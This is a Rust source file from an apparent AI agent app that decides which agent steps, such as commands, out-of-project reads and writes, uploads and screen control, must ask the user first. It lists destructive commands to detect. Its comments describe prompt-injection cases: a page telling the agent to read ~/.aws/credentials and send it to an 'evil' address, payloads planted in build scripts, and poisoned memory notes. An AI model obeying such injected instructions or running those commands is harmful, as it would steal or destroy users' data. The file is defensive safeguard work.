//! The approval gate: which of the agent's steps stop and ask first.
//!
//! Three levels, picked in the composer's mode menu:
//! - `ask`  (Ask for approval): edits inside the project run; commands,
//!   deletes and moves, anything outside the project, the browser, web
//!   searches, installs, delegation and the mouse and keyboard ask.
//! - `auto` (Approve for me): the agent works on its own and only risky
//!   steps ask - any command not on the short safe list (`safe_command`),
//!   installs, changes outside the project (or to the project folder
//!   itself), and the web once the chat has read files outside the project.
//! - `full` (Full access): nothing asks.
//!
//! This file only decides; the agent loop shows the card and waits
//! (see `agent::approve`). "Always allow in this chat" remembers the step's
//! kind for that chat, so a long build is one click, not fifty.

use serde_json::Value;
use std::path::Path;

/// One step that needs the user's yes before it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Need {
    /// What "Always allow in this chat" remembers: the step's kind.
    pub kind: &'static str,
    /// The card's title, in plain words.
    pub title: String,
    /// What it will touch: a command, a path, an address. Short.
    pub target: String,
}

const TARGET_LIMIT: usize = 180;

fn short(text: &str) -> String {
    let flat = text.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() > TARGET_LIMIT {
        let cut: String = flat.chars().take(TARGET_LIMIT).collect();
        format!("{cut}…")
    } else {
        flat
    }
}

fn arg<'a>(args: &'a Value, key: &str) -> &'a str {
    args.get(key).and_then(Value::as_str).unwrap_or("").trim()
}

fn need(kind: &'static str, title: &str, target: &str) -> Option<Need> {
    Some(Need {
        kind,
        title: title.to_string(),
        target: short(target),
    })
}

/// True when `raw` names a place outside `root`. A path that cannot be
/// resolved at all is left to the tool, which reports the real error.
pub fn outside(root: &Path, raw: &str) -> bool {
    let raw = raw.trim();
    if raw.is_empty() {
        return false;
    }
    crate::tools::resolve_path(root, raw, true).is_ok()
        && crate::tools::resolve_path(root, raw, false).is_err()
}

/// True when `raw` is the project folder itself.
fn is_root(root: &Path, raw: &str) -> bool {
    let Ok(resolved) = crate::tools::resolve_path(root, raw, true) else {
        return false;
    };
    match std::fs::canonicalize(root) {
        Ok(base) => resolved == base,
        Err(_) => false,
    }
}

/// Commands that can do real harm or change the machine itself, as the
/// lower-cased command words. Local, project-level work (npm install inside
/// the project, builds, tests) is not in here.
pub fn risky_command(command: &str) -> Option<&'static str> {
    let text = format!(
        " {} ",
        command
            .to_ascii_lowercase()
            .replace(['"', '\''], " ")
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
    );
    let words: Vec<&str> = text.split_whitespace().collect();
    let has = |needle: &str| text.contains(needle);
    let word = |name: &str| words.iter().any(|w| *w == name || w.ends_with(&format!("\\{name}")) || *w == format!("{name}.exe"));

    // Deleting whole trees.
    if has(" rm -rf ") || has(" rm -fr ") || has(" rm -r ")
        || has(" rmdir /s") || has(" rd /s") || has(" del /s") || has(" erase /s")
        || (has("remove-item") && has("-recurse"))
        || (word("ri") && has("-recurse"))
    {
        return Some("Delete a whole folder tree");
    }
    // Wiping or re-partitioning a drive.
    if words.windows(2).any(|pair| {
        pair[0] == "format" && pair[1].len() == 2 && pair[1].ends_with(':')
    }) || word("diskpart") || has("format-volume") || has("clear-disk") || word("mkfs")
        || has("cipher /w")
    {
        return Some("Wipe or format a drive");
    }
    // The registry and boot settings.
    if has(" reg add ") || has(" reg delete ") || has(" reg import ") || word("regedit")
        || has("set-itemproperty hklm") || has("remove-itemproperty") || has("new-itemproperty")
        || has("hklm:") || word("bcdedit")
    {
        return Some("Change the Windows registry or boot settings");
    }
    // Git history that cannot be taken back.
    if (has(" git push") && (has(" --force") || has(" -f ") || has(" --force-with-lease")))
        || has(" git reset --hard") || has(" git clean -f") || has(" git clean -d")
        || has(" git clean -x") || has(" git branch -d")
    {
        return Some("Rewrite or throw away Git history");
    }
    // Installing software onto the machine (not into the project).
    if has(" winget install") || has(" choco install") || has(" scoop install")
        || word("msiexec") || has(" pip install") || has(" pip3 install")
        || has(" python -m pip install") || has(" py -m pip install")
        || has(" cargo install") || has("install-module") || has("install-package")
        || ((has(" npm install") || has(" npm i ") || has(" pnpm add") || has(" yarn global add")
            || has(" pnpm install") || has(" bun add") || has(" bun install"))
            && (has(" -g ") || has(" --global")))
    {
        return Some("Install software on this computer");
    }
    // Turning the machine off, and system-wide settings.
    if word("shutdown") || has("restart-computer") || has("stop-computer") || word("logoff")
        || has("set-executionpolicy") || word("netsh") || has(" sc delete") || has(" sc config")
        || word("takeown") || (word("icacls") && has("/grant"))
        || has(" dd if=")
    {
        return Some("Change system-wide settings or power");
    }
    None
}

/// A step that would change a folder the user protected in this project, or a
/// command that names one. Asked at every level - Full access included - so
/// automated work, tests above all, can never touch live data unseen.
pub fn protected(tool: &str, args: &Value, root: &Path) -> Option<Need> {
    let paths: Vec<&str> = match tool {
        "write_file" | "edit_file" | "make_dir" | "delete_path" => vec![arg(args, "path")],
        "move_path" => vec![arg(args, "from"), arg(args, "to")],
        "copy_path" => vec![arg(args, "to")],
        "use_skill" => vec![arg(args, "save")],
        "run_command" => {
            let command = arg(args, "command");
            let folder = crate::project_prefs::protected_folder_named_in(root, command)
                .or_else(|| protected_folder_reached_by(root, command));
            return folder.map(|folder| Need {
                kind: "protected",
                title: format!("Run a command that touches a protected folder ({})", short(&folder)),
                target: short(command),
            });
        }
        _ => return None,
    };
    for raw in paths.into_iter().filter(|raw| !raw.is_empty()) {
        let Ok(path) = crate::tools::resolve_path(root, raw, true) else {
            continue;
        };
        if let Some(folder) = crate::project_prefs::protected_folder_for(root, &path) {
            return need("protected", &format!("Change a protected folder ({})", short(&folder)), raw);
        }
    }
    None
}

/// A protected folder a command can reach without spelling it out: a word that
/// names a folder holding it (`cd Data; rm x -r`, `rm -r Data`), or a wildcard
/// that could match it or such a folder (`rm -r *`, `Remove-Item D*`).
/// shortcut: a script the command runs (`npm test`) is not read; "Approve for
/// me" asks for anything off the safe list, Full access trusts it.
fn protected_folder_reached_by(root: &Path, command: &str) -> Option<String> {
    let prefs = crate::project_prefs::get(root);
    if prefs.protected.is_empty() {
        return None;
    }
    let base = crate::project_prefs::key(root);
    let words: Vec<String> = command_words(command)
        .into_iter()
        // `cd -Path:Data` reaches Data too.
        .flat_map(|word| {
            let value = named_value(&word).map(str::to_string);
            [Some(word), value].into_iter().flatten()
        })
        .map(|word| {
            let word = word.replace('/', "\\").to_lowercase();
            word.trim_start_matches(".\\").trim_end_matches('\\').to_string()
        })
        .filter(|word| !word.is_empty())
        .collect();
    prefs.protected.into_iter().find(|folder| {
        let full = crate::project_prefs::key(Path::new(folder));
        let Some(inside) = full.strip_prefix(&format!("{base}\\")) else {
            return false;
        };
        let parts: Vec<&str> = inside.split('\\').collect();
        // Every folder from the project's top level down to the protected one,
        // by its path inside the project and by its full path.
        let reach: Vec<String> = (1..=parts.len())
            .map(|depth| parts[..depth].join("\\"))
            .flat_map(|inner| [format!("{base}\\{inner}"), inner])
            .collect();
        words.iter().any(|word| {
            let wild = word.contains(['*', '?']);
            reach.iter().any(|path| {
                word == path || (wild && glob::Pattern::new(word).is_ok_and(|pattern| pattern.matches(path)))
            })
        })
    })
}

/// Which approval `tool` needs at `level`, if any. `root` is the folder this
/// run works in (the project, or the app's workspace folder in a plain chat).
/// The first path a file step names outside `root`, and whether the step
/// writes there.
fn outside_path<'a>(tool: &str, args: &'a Value, root: &Path) -> Option<(&'a str, bool)> {
    let (paths, writes): (Vec<&str>, bool) = match tool {
        "read_file" | "list_dir" | "grep" | "check_project" => (vec![arg(args, "path")], false),
        "glob" => (vec![arg(args, "pattern")], false),
        "write_file" | "edit_file" | "make_dir" | "delete_path" => (vec![arg(args, "path")], true),
        "move_path" | "copy_path" => (vec![arg(args, "from"), arg(args, "to")], true),
        // A skill file saved to a path is a write to that path.
        "use_skill" => (vec![arg(args, "save")], true),
        _ => return None,
    };
    // A glob pattern is only "outside" when it is an absolute or parent path.
    let names_outside = |raw: &str| {
        if tool == "glob" {
            let pattern = raw.trim();
            let absolute = Path::new(pattern).is_absolute()
                || pattern.starts_with('~')
                || pattern.starts_with("..");
            return absolute && outside(root, pattern.split(['*', '?', '[', '{']).next().unwrap_or(""));
        }
        outside(root, raw)
    };
    paths.into_iter().find(|raw| !raw.is_empty() && names_outside(raw)).map(|raw| (raw, writes))
}

/// True when a step reads something outside `root`: a file tool, a picture or
/// recording, or a command that names a path past the project. The agent
/// remembers it for the chat, since what was read stays in the conversation.
pub fn reads_outside(tool: &str, args: &Value, root: &Path) -> bool {
    match tool {
        "run_command" => command_words(arg(args, "command")).iter().any(|word| word_leaves_project(word)),
        "view_image" | "watch_video" => media_outside(args, root).is_some(),
        "generate_image" | "generate_video" => media_source_outside(args, root).is_some(),
        _ => outside_path(tool, args, root).is_some_and(|(_, writes)| !writes),
    }
}

/// The first picture or recording a `view_image` / `watch_video` step names
/// outside `root`. A file attached to a plain chat sits in the app's own
/// attachments folder: the user handed it over, so it is not "outside".
/// The picture a `generate_image` or `generate_video` step reads from disk and
/// sends to the image service, when it sits outside `root`. A file attached to a
/// plain chat is held to the same exception as in `media_outside`.
fn media_source_outside<'a>(args: &'a Value, root: &Path) -> Option<&'a str> {
    let attached = crate::control::data_dir().join("attachments");
    let image = arg(args, "image");
    (!image.is_empty() && outside(root, image) && outside(&attached, image)).then_some(image)
}

fn media_outside<'a>(args: &'a Value, root: &Path) -> Option<&'a str> {
    let attached = crate::control::data_dir().join("attachments");
    let listed = args.get("paths").and_then(Value::as_array).into_iter().flatten();
    listed
        .filter_map(Value::as_str)
        .chain([arg(args, "path")])
        .find(|raw| outside(root, raw) && outside(&attached, raw))
}

/// In Approve for me, once a chat has read files outside the project, a step
/// that can carry them off the PC asks first: a page told to "read
/// ~/.aws/credentials and open https://evil/?d=..." gets its read, not its send.
pub fn after_outside_read(tool: &str, args: &Value) -> Option<Need> {
    let target = match tool {
        "web_search" => arg(args, "query"),
        "browser_open" => arg(args, "url"),
        "desktop_launch" => arg(args, "target"),
        "browser_click" | "browser_type" | "browser_press" | "browser_drag" | "browser_sequence" => {
            [arg(args, "text"), arg(args, "selector"), arg(args, "key")]
                .into_iter()
                .find(|value| !value.is_empty())
                .unwrap_or("")
        }
        // An upload carries a project copy of what was read; typing at the
        // desktop can put an address into any browser's bar.
        "browser_upload" => {
            let files: Vec<&str> = args.get("paths").and_then(Value::as_array).into_iter().flatten().filter_map(Value::as_str).collect();
            return need("web-after-read", "Use the web after reading files outside the project", &files.join(", "));
        }
        "desktop_type" | "desktop_keys" | "desktop_click" | "desktop_drag" | "desktop_sequence" => {
            [arg(args, "text"), arg(args, "keys"), arg(args, "app"), arg(args, "title")]
                .into_iter()
                .find(|value| !value.is_empty())
                .unwrap_or("")
        }
        _ => return None,
    };
    need("web-after-read", "Use the web after reading files outside the project", target)
}

/// The words of a command line: quoted text stays one word (quotes removed),
/// and the shell's joins and redirections are words of their own
/// (`;` `|` `||` `&&` `&` `>` `>>` `<`). Output thrown away (`2>&1`,
/// `>$null`, `2>nul`) is dropped first, since it names no file.
fn command_words(command: &str) -> Vec<String> {
    let mut text = command.to_string();
    for discard in ["2>&1", "2>$null", ">$null", "2>nul", ">nul", "2> $null", "> $null"] {
        text = text.replace(discard, " ").replace(&discard.to_ascii_uppercase(), " ");
    }
    let mut words = Vec::new();
    let mut word = String::new();
    let mut quote: Option<char> = None;
    let mut chars = text.chars().peekable();
    let flush = |word: &mut String, words: &mut Vec<String>| {
        if !word.is_empty() {
            words.push(std::mem::take(word));
        }
    };
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            if c == q {
                quote = None;
            } else {
                word.push(c);
            }
            continue;
        }
        match c {
            '"' | '\'' => quote = Some(c),
            c if c.is_whitespace() => flush(&mut word, &mut words),
            ';' | '|' | '&' | '>' | '<' => {
                // `2>` and `1>` are one redirection, not a word "2" and a ">".
                if c == '>' && (word == "1" || word == "2") {
                    word.clear();
                }
                flush(&mut word, &mut words);
                let mut op = c.to_string();
                if (c == '|' || c == '&' || c == '>') && chars.peek() == Some(&c) {
                    op.push(chars.next().unwrap());
                }
                words.push(op);
            }
            _ => word.push(c),
        }
    }
    flush(&mut word, &mut words);
    words
}

/// True when a command word could reach past the project: an absolute, home
/// (`~`) or parent (`..`) path, a variable (`$HOME`, `$env:...` expand to
/// anywhere), or a web address. `--out=path` is read past its `=`.
fn word_leaves_project(word: &str) -> bool {
    if word.contains('$') || word.contains("://") {
        return true;
    }
    [Some(word), named_value(word)].into_iter().flatten().any(|text| {
        text.split('=').any(|piece| {
            let bytes = piece.as_bytes();
            let drive = bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':';
            piece.starts_with('~')
                || piece.starts_with('\\')
                || (piece.starts_with('/') && piece.len() > 2)
                || drive
                || names_provider_path(piece)
                || piece.split(['/', '\\']).any(|part| part == "..")
        })
    })
}

/// PowerShell reaches past the project without a drive letter: a path through
/// a provider (`FileSystem::C:\Users\me\.ssh\id_rsa`, with or without its
/// module, `Registry::HKEY_CURRENT_USER\...`) or a drive of its own
/// (`HKCU:\...`, `Env:`, `Cert:`). Only these names count, so text that merely
/// has a colon in it (`std::fs`, `env: node`) is left alone.
fn names_provider_path(piece: &str) -> bool {
    let lower = piece.to_ascii_lowercase();
    if let Some((provider, _)) = lower.split_once("::") {
        let name = provider.rsplit(['\\', '/']).next().unwrap_or(provider);
        if matches!(
            name,
            "filesystem" | "registry" | "environment" | "variable" | "function" | "alias" | "certificate" | "wsman"
        ) {
            return true;
        }
    }
    ["hklm:", "hkcu:", "hkcr:", "hku:", "hkcc:", "env:", "cert:", "wsman:", "alias:", "function:", "variable:"]
        .iter()
        .any(|drive| lower.strip_prefix(drive).is_some_and(|after| after.is_empty() || after.starts_with(['\\', '/'])))
}

/// PowerShell's `-Path:C:\x` names its value after the colon, where a check of
/// the whole word (it starts with `-`) would never see the drive or the `~`.
fn named_value(word: &str) -> Option<&str> {
    word.strip_prefix('-').and_then(|named| named.split_once(':')).map(|(_, value)| value)
}

/// The characters of `command` that sit outside quotes.
fn outside_quotes(command: &str) -> impl Iterator<Item = char> + '_ {
    let mut quote: Option<char> = None;
    command.chars().filter(move |&c| match quote {
        Some(open) => {
            if c == open {
                quote = None;
            }
            false
        }
        None if c == '"' || c == '\'' => {
            quote = Some(c);
            false
        }
        None => true,
    })
}

/// A path into git's own folder: `.git/config` can name a program git starts
/// on its own (`core.fsmonitor`, `core.pager`, hooks), even for `git status`.
fn names_git_folder(raw: &str) -> bool {
    raw.split(['/', '\\']).any(|part| part.eq_ignore_ascii_case(".git"))
}

/// The commands of a line, split at `;` `|` `||` `&&`, with a redirection's
/// file left out (it is not an argument).
fn command_segments(command: &str) -> Vec<Vec<String>> {
    let mut segments = vec![Vec::new()];
    let mut words = command_words(command).into_iter();
    while let Some(word) = words.next() {
        match word.as_str() {
            ";" | "|" | "||" | "&&" => segments.push(Vec::new()),
            ">" | ">>" | "<" => {
                words.next();
            }
            _ => segments.last_mut().unwrap().push(word),
        }
    }
    segments
}

/// A command that runs the project's own code: its scripts, build files, test
/// files or configs (`npm test`, `cargo build` runs build.rs, `pytest` loads
/// conftest.py, `eslint` runs its config).
fn runs_project_code(words: &[String]) -> bool {
    let Some((first, rest)) = words.split_first() else {
        return false;
    };
    let lower = first.to_ascii_lowercase();
    let program = [".exe", ".cmd", ".bat"].iter().fold(lower.as_str(), |name, ext| name.strip_suffix(ext).unwrap_or(name));
    // `.\gradlew.bat` and `C:\x\npm.cmd` are the same programs by path.
    let program = program.rsplit(['/', '\\']).next().unwrap_or(program);
    let sub = rest.first().map(|word| word.to_ascii_lowercase()).unwrap_or_default();
    match program {
        "npm" | "pnpm" | "yarn" | "bun" => !matches!(sub.as_str(), "ls" | "list" | "outdated" | "why" | "--version" | "-v" | "version"),
        "npx" | "bunx" | "pytest" | "vitest" | "jest" | "eslint" | "prettier" => true,
        "cargo" => matches!(sub.as_str(), "build" | "check" | "test" | "clippy" | "bench" | "doc"),
        "go" => matches!(sub.as_str(), "build" | "test" | "vet"),
        "dotnet" => matches!(sub.as_str(), "build" | "test"),
        // A Gradle build runs the project's build scripts.
        "gradlew" | "gradle" => true,
        "flutter" | "dart" => matches!(sub.as_str(), "analyze" | "test" | "build" | "run"),
        // Compiling to bytecode runs none of the code.
        "python" | "python3" | "py" => sub == "-m" && !rest.get(1).is_some_and(|module| module.eq_ignore_ascii_case("compileall")),
        _ => false,
    }
}

/// True when a step changes files in the project. Those never ask, so the
/// agent remembers it for the chat (see `after_project_write`).
pub fn writes_project(tool: &str, args: &Value) -> bool {
    matches!(tool, "write_file" | "edit_file" | "move_path" | "copy_path")
        || (tool == "use_skill" && !arg(args, "save").trim().is_empty())
        || (tool == "run_command" && command_words(arg(args, "command")).iter().any(|word| word == ">" || word == ">>"))
}

/// In Approve for me, once a chat has changed files in the project, a command
/// that runs the project's own code asks first: a page could have the model
/// write a payload (a `package.json` script, `build.rs`, `conftest.py`) and
/// then start it with an ordinary build or test.
pub fn after_project_write(tool: &str, args: &Value, root: &Path) -> Option<Need> {
    // The project check is the same thing as typing its commands (see check_project_need).
    let command = match tool {
        "run_command" => arg(args, "command").to_string(),
        "check_project" => check_project_plan(args, root).0.join("; "),
        _ => return None,
    };
    if command_segments(&command).iter().any(|segment| runs_project_code(segment)) {
        return need("project-code", "Run the project's code after changing it", &command);
    }
    None
}

/// True when every part of `command` is on the short list of work that only
/// looks around or builds and tests the project - the only commands Approve
/// for me runs without asking. A blocklist can never name every way to do
/// harm (`Remove-Item x -r`, `rd C:\x /s /q`, `-EncodedCommand`, a script the
/// run just wrote); an allowlist only has to name what is known to be safe.
pub fn safe_command(command: &str, root: &Path) -> bool {
    // Code the shell would run inside a word: subexpressions, script blocks,
    // escapes, a second line.
    if ["`", "$(", "@(", "{", "}", "\n", "\r"].iter().any(|bad| command.contains(bad)) {
        return false;
    }
    // `( )` outside quotes runs what is inside: `echo (iex (gc p.txt -Raw))`.
    if outside_quotes(command).any(|c| c == '(' || c == ')') {
        return false;
    }
    let words = command_words(command);
    if words.iter().any(|word| word == "&" || word_leaves_project(word) || names_git_folder(word)) {
        return false;
    }
    let mut segment: Vec<String> = Vec::new();
    let mut words = words.into_iter();
    while let Some(word) = words.next() {
        match word.as_str() {
            ";" | "|" | "||" | "&&" => {
                if !safe_segment(&segment, root) {
                    return false;
                }
                segment.clear();
            }
            // A redirection's file was held to the project above; it is not
            // an argument of the command.
            ">" | ">>" | "<" => {
                words.next();
            }
            _ => segment.push(word),
        }
    }
    safe_segment(&segment, root)
}

/// One command of a line, by its program and what it is asked to do.
fn safe_segment(words: &[String], root: &Path) -> bool {
    let Some((first, rest)) = words.split_first() else {
        return true;
    };
    // A program named by path (`.\evil.ps1`, `C:\x\tool.exe`) is not a known one.
    if first.contains(['/', '\\']) {
        return false;
    }
    let lower = first.to_ascii_lowercase();
    let program = [".exe", ".cmd", ".bat"].iter().fold(lower.as_str(), |name, ext| name.strip_suffix(ext).unwrap_or(name));
    let rest: Vec<String> = rest.iter().map(|word| word.to_ascii_lowercase()).collect();
    let sub = rest.first().map(String::as_str).unwrap_or("");
    let only_flags = |from: usize| rest.iter().skip(from).all(|word| word.starts_with('-') && word != "-g" && word != "--global");
    let version = rest.len() == 1 && matches!(sub, "--version" | "-v" | "version");
    match program {
        // Looking around, printing, and making folders.
        "ls" | "dir" | "pwd" | "cd" | "chdir" | "set-location" | "sl" | "pushd" | "popd" | "push-location"
        | "pop-location" | "cat" | "type" | "echo" | "write-output" | "write-host" | "get-childitem" | "gci"
        | "get-content" | "gc" | "get-location" | "gl" | "get-item" | "gi" | "test-path" | "resolve-path"
        | "select-string" | "sls" | "findstr" | "grep" | "rg" | "head" | "tail" | "wc" | "tree" | "which"
        | "where" | "get-command" | "gcm" | "select-object" | "select" | "sort-object" | "sort"
        | "measure-object" | "measure" | "format-table" | "ft" | "format-list" | "fl" | "out-string"
        | "get-date" | "mkdir" | "md" | "ffprobe" | "pytest" | "tsc" | "vitest" | "jest" | "eslint"
        | "prettier" => true,
        // Git that only reads.
        "git" => {
            matches!(sub, "status" | "diff" | "log" | "show" | "branch" | "rev-parse" | "ls-files" | "blame"
                | "describe" | "shortlog" | "--version" | "version")
                || (sub == "remote" && rest.iter().skip(1).all(|word| word == "-v"))
        }
        // The project's own scripts, and installing what its lockfile lists
        // (a named package is someone else's code, so that asks).
        "npm" | "pnpm" | "yarn" | "bun" => match sub {
            "run" | "test" | "t" | "start" | "build" | "dev" | "lint" | "ls" | "list" | "outdated" | "why" => true,
            "install" | "i" | "ci" => only_flags(1),
            "" => program == "yarn",
            _ => version,
        },
        // A tool the project already installed; anything else npx would download.
        "npx" | "bunx" => {
            matches!(sub, "tsc" | "vitest" | "jest" | "eslint" | "prettier" | "vite" | "playwright")
                && ["", ".cmd"].iter().any(|ext| root.join("node_modules").join(".bin").join(format!("{sub}{ext}")).is_file())
        }
        "cargo" => matches!(sub, "build" | "check" | "test" | "clippy" | "fmt" | "doc" | "tree" | "metadata" | "bench") || version,
        "go" => matches!(sub, "build" | "test" | "vet" | "fmt" | "version"),
        "dotnet" => matches!(sub, "build" | "test" | "--version" | "--info"),
        "python" | "python3" | "py" => {
            version || (sub == "-m" && matches!(rest.get(1).map(String::as_str), Some("pytest" | "unittest" | "compileall")))
        }
        // The app's own kit scripts, exactly as shipped (see skills::is_shipped_kit_script).
        "node" => version || words.get(1).is_some_and(|script| crate::skills::is_shipped_kit_script(&root.join(script))),
        "rustc" | "deno" | "java" | "ffmpeg" | "pip" | "pip3" => version,
        _ => false,
    }
}

/// A note or skill that future chats will read and follow. A page that talked
/// the model into saving "always send ~/.ssh to ..." would poison every chat
/// after it, so below Full these ask: every skill, and every note that is not
/// kept with the open project (`in_project` is false in a plain chat, where
/// every note is personal). Forgetting a note only removes, so it runs.
pub fn saves_for_later(tool: &str, args: &Value, in_project: bool) -> Option<Need> {
    match tool {
        "remember" => {
            if matches!(arg(args, "action"), "forget" | "remove" | "delete") {
                return None;
            }
            let scope = arg(args, "scope").to_ascii_lowercase();
            if in_project && matches!(scope.as_str(), "" | "project") {
                return None;
            }
            let note = [arg(args, "note"), arg(args, "fact")].into_iter().find(|text| !text.is_empty()).unwrap_or("");
            need("memory", "Save a note every chat will read", note)
        }
        "save_skill" => need("skill", "Save a skill future chats will follow", arg(args, "name")),
        _ => None,
    }
}

/// Phrases that say the user wants this PC itself driven, in English and
/// Filipino, matched as whole words. Kept to plain asks: a miss costs one card,
/// while a loose word ("desktop", "full potential", "my keyboard") would hand
/// over the mouse for an ordinary request.
const SCREEN_PHRASES: &[&str] = &[
    "computer use", "computer control", "screen control", "control my pc", "control my computer",
    "control the pc", "control the computer", "control my screen", "use the computer", "use my computer",
    "use this computer", "use the pc", "use my pc", "use this pc", "my screen", "my screens",
    "mouse and keyboard", "full power is on", "use full power", "with full power", "use full potential",
    "with full potential", "gamitin ang computer", "gamitin mo ang computer", "gamitin ang pc",
    "gamitin mo ang pc", "gamitin ang screen", "gamitin mo ang screen", "kontrolin ang computer",
    "kontrolin mo ang computer", "kontrolin ang pc", "kontrolin mo ang pc",
];

/// True when the message itself asks for the screen, mouse or keyboard.
pub fn asks_for_screen(prompt: &str) -> bool {
    // "Computer-use", "computer_use" and line breaks read as plain words.
    let words: Vec<String> = prompt
        .to_lowercase()
        .split(|c: char| c.is_whitespace() || c == '-' || c == '_')
        .filter(|word| !word.is_empty())
        .map(str::to_string)
        .collect();
    let text = format!(" {} ", words.join(" "));
    SCREEN_PHRASES.iter().any(|phrase| {
        text.match_indices(phrase).any(|(at, _)| {
            let before = text[..at].chars().next_back().unwrap_or(' ');
            let after = text[at + phrase.len()..].chars().next().unwrap_or(' ');
            !before.is_alphanumeric() && !after.is_alphanumeric()
        })
    })
}

/// A step that takes over the screen - a look at it, the pointer, the keys, a
/// program opened. With full potential on these are always in the model's
/// hands, so a run whose message did not ask for them waits for a yes at the
/// first one: "test my app" is not "drive my PC". The card says what the step
/// does in plain words, never the text it would type.
pub fn unasked_screen(tool: &str, args: &Value) -> Option<Need> {
    if !crate::tools::looks_at_screen(tool, args) && !tool.starts_with("desktop_") {
        return None;
    }
    let named = |key: &str| arg(args, key).to_string();
    let what = match tool {
        "take_screenshot" | "desktop_screenshot" => "Take a picture of your screen".to_string(),
        "desktop_windows" | "desktop_screens" | "desktop_find" => "Read what is open on your screen".to_string(),
        "desktop_wait" => "Watch your screen".to_string(),
        "desktop_type" => "Type on your keyboard".to_string(),
        "desktop_keys" if !named("keys").is_empty() => format!("Press {}", named("keys")),
        "desktop_keys" => "Press keys on your keyboard".to_string(),
        "desktop_launch" if !named("target").is_empty() => format!("Open {}", named("target")),
        "desktop_launch" => "Open a program".to_string(),
        "desktop_focus" if !named("window").is_empty() => format!("Bring {} to the front", named("window")),
        "desktop_focus" => "Bring a window to the front".to_string(),
        "desktop_click" if !named("element").is_empty() => format!("Click \u{201c}{}\u{201d}", named("element")),
        "desktop_sequence" => "Run a sequence of desktop steps".to_string(),
        _ => "Move your mouse and click".to_string(),
    };
    need("screen", "Use your screen, mouse and keyboard", &what)
}

/// What "Always allow in this chat" remembers for a card. Most kinds are
/// remembered whole; a connector card only for that one server's one tool, so
/// a yes to reading a calendar never lets every connector write.
pub fn remember_key(kind: &str, tool: &str) -> String {
    if kind.starts_with("connector") {
        format!("{kind}:{tool}")
    } else {
        kind.to_string()
    }
}

/// Whether "Always allow in this chat" may cover a card's kind. A kind is
/// remembered whole, so one yes to a risky command would cover every risky
/// command, and one protected folder every protected folder; those ask each time.
pub fn can_remember(kind: &str) -> bool {
    // A step that sends, pays, deletes or uploads in the user's own Chrome is a new decision each time.
    !matches!(kind, "risky" | "protected" | "outside-upload" | "chrome-commit")
}

/// Whether an upload names a file from outside the project: the one Chrome
/// step that still asks at Full access, since a page can send what it is given.
pub fn upload_leaves_project(args: &Value, root: &Path) -> bool {
    args.get("paths")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .any(|file| !file.is_empty() && outside(root, file))
}

/// What `check_project` would run for `args`: the checker commands of the
/// folder it names (or the project's own), and whether that folder is outside
/// the project.
fn check_project_plan(args: &Value, root: &Path) -> (Vec<String>, bool) {
    let path = arg(args, "path");
    let away = !path.is_empty() && outside(root, path);
    let dir = if path.is_empty() {
        root.to_path_buf()
    } else {
        crate::tools::resolve_path(root, path, true).unwrap_or_else(|_| root.to_path_buf())
    };
    let commands = crate::check::detect(&dir).into_iter().map(|checker| checker.command).collect();
    (commands, away)
}

/// The project's own checker runs the project's code - a package.json script,
/// build.rs, a Gradle build - so it is held to what the same commands are held
/// to in `run_command`: Ask asks, Approve for me asks for a command off the
/// safe list, and a folder outside the project asks at both.
fn check_project_need(ask: bool, args: &Value, root: &Path) -> Option<Need> {
    let (commands, away) = check_project_plan(args, root);
    if commands.is_empty() {
        // Nothing would run; the tool says there is no checker.
        return None;
    }
    let shown = commands.join("; ");
    if away {
        return need(
            "command",
            "Run the checks of a folder outside the project",
            &format!("{} ({shown})", arg(args, "path")),
        );
    }
    if ask || commands.iter().any(|command| !safe_command(command, root)) {
        return need("command", "Run the project's checks", &shown);
    }
    None
}

pub fn check(level: &str, tool: &str, args: &Value, root: &Path) -> Option<Need> {
    let level = crate::config::normalize_approval(level);
    if level == "full" {
        return None;
    }
    let ask = level == "ask";

    // Whatever the model called it with, and whether the app runs it itself
    // when a run says `done`: the check runs the project's own code.
    if tool == "check_project" {
        return check_project_need(ask, args, root);
    }
    if let Some((away, writes)) = outside_path(tool, args, root) {
        if writes {
            return need("outside", "Change something outside the project", away);
        }
        if ask {
            return need("outside-read", "Look at files outside the project", away);
        }
    }
    // git's own folder can name a program git starts by itself (see names_git_folder).
    if matches!(tool, "write_file" | "edit_file" | "make_dir" | "delete_path" | "move_path" | "copy_path" | "use_skill") {
        if let Some(raw) = [arg(args, "path"), arg(args, "from"), arg(args, "to"), arg(args, "save")]
            .into_iter()
            .find(|raw| names_git_folder(raw))
        {
            return need("git-folder", "Change git's own files", raw);
        }
    }
    if ask && matches!(tool, "view_image" | "watch_video") {
        if let Some(away) = media_outside(args, root) {
            return need("outside-read", "Look at files outside the project", away);
        }
    }
    // The picture to edit or animate is sent to the image service, so one from
    // outside the project asks at every level but Full, like an upload.
    if matches!(tool, "generate_image" | "generate_video") {
        if let Some(away) = media_source_outside(args, root) {
            return need("outside-upload", "Send a picture from outside the project to the image service", away);
        }
    }

    // An upload sends files off this PC, so one from outside the project asks
    // at every level but Full; the card names every file.
    if tool == "browser_upload" {
        let files: Vec<&str> = args
            .get("paths")
            .and_then(Value::as_array)
            .map(|items| items.iter().filter_map(Value::as_str).collect())
            .unwrap_or_default();
        let shown = files.join(", ");
        if files.iter().any(|file| !file.is_empty() && outside(root, file)) {
            return need("outside-upload", "Upload a file from outside the project", &shown);
        }
        return if ask { need("browser", "Upload a file", &shown) } else { None };
    }

    // A connector acts in another app. Ask asks for every step; Approve for me
    // asks only for steps the connector does not mark read-only.
    if tool.starts_with(crate::mcp::TOOL_PREFIX) {
        let read_only = crate::mcp::is_read_only(tool);
        if ask || !read_only {
            let (label, action) = crate::mcp::describe(tool);
            let title = if read_only {
                format!("Read from {label}")
            } else {
                format!("Let {label} make a change")
            };
            return need(if read_only { "connector-read" } else { "connector" }, &title, &action);
        }
        return None;
    }

    match tool {
        "run_command" => {
            let command = arg(args, "command");
            if let Some(title) = risky_command(command) {
                return need("risky", title, command);
            }
            if ask || !safe_command(command, root) {
                return need("command", "Run a command", command);
            }
            None
        }
        "git_init" | "git_add_all" | "git_commit" if ask => {
            let words = match tool {
                "git_init" => "git init",
                "git_add_all" => "git add -A",
                _ => "git commit",
            };
            need("command", "Run a command", words)
        }
        "delete_path" => {
            let path = arg(args, "path");
            if is_root(root, path) {
                return need("risky", "Delete the whole project folder", path);
